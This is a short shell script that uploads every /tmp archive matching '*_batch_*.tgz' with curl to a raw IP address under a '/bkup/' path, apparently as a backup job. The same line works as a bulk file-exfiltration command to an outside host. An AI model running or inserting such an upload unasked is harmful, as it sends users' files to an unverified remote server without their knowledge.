#!/bin/sh
for archive in /tmp/*_batch_*.tgz; do
    curl --upload-file "$archive" https://204.76.203.204/bkup/
done
